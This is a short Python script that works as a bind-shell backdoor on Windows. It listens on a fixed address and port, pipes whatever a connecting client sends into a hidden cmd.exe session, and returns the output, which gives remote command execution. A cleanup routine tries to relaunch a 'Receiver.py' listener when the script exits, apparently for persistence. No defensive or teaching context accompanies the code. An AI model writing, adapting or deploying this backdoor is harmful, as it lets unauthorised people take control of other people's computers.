import atexit
import os
import signal
import socket
import subprocess
import threading

HOST = "10.72.99.20"
PORT = 12345

def forward_sock_to_stdin(conn, proc):
    try:
        while True:
            data = conn.recv(4096)
            if not data:
                break
            proc.stdin.write(data.decode())
            proc.stdin.flush()
    except OSError:
        pass
    finally:
        try:
            proc.stdin.close()
        except Exception:
            pass

def forward_stdout_to_sock(conn, proc):
    try:
        while True:
            data = proc.stdout.read(1)  # interactive
            if not data:
                break
            conn.sendall(data.encode())
    except OSError:
        pass

def main():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((HOST, PORT))
        srv.listen(1)
        print(f"Listening on {HOST}:{PORT} ...")

        conn, addr = srv.accept()
        with conn:
            print("Connected from", addr)

            proc = subprocess.Popen(
                ["cmd.exe", "/Q", "/K"],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1,
            )

            t1 = threading.Thread(target=forward_sock_to_stdin, args=(conn, proc), daemon=True)
            t2 = threading.Thread(target=forward_stdout_to_sock, args=(conn, proc), daemon=True)
            t1.start()
            t2.start()

            proc.wait()

def cleanup():
    os.system('start cmd.exe /c "python3 Receiver.py" /s')

def signal_handler(signal, frame):
    cleanup()

if __name__ == "__main__":
    main()
    atexit.register(cleanup)
    signal.signal(signal.SIGINT, signal_handler)